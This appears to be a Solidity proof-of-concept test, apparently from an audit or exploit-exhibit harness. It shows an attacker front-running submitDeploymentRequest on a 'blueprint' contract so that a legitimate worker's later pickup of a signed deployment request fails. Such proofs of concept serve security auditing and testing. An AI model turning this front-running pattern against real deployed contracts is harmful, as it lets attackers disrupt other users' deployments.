// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address signer = vm.addr(0xA11CE);
        address attacker = address(0xA77AC);
        address worker1 = address(0xB0B1);
        address worker2 = address(0xB0B2);
        _attacker(attacker);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 projectA = keccak256("projectA");
        bytes32 reqA = _createSignedRequest(signer, projectA, "proposalA", "serverA");

        vm.startPrank(worker1);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA)
        );
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        bytes32 projectB = keccak256("projectB");
        bytes32 reqB = _createSignedRequest(signer, projectB, "proposalB", "serverB");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, reqB);

        vm.startPrank(worker2);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        vm.stopPrank();
        assertFalse(okAfter, "after probe should fail");
    }

    function _createSignedRequest(
        address signer,
        bytes32 projectId,
        string memory proposal,
        string memory serverURL
    ) private returns (bytes32 requestID) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        requestID = blueprint.createAgentWithTokenWithSig(
            projectId, proposal, address(0), serverURL, address(mockToken), sig
        );
    }
}
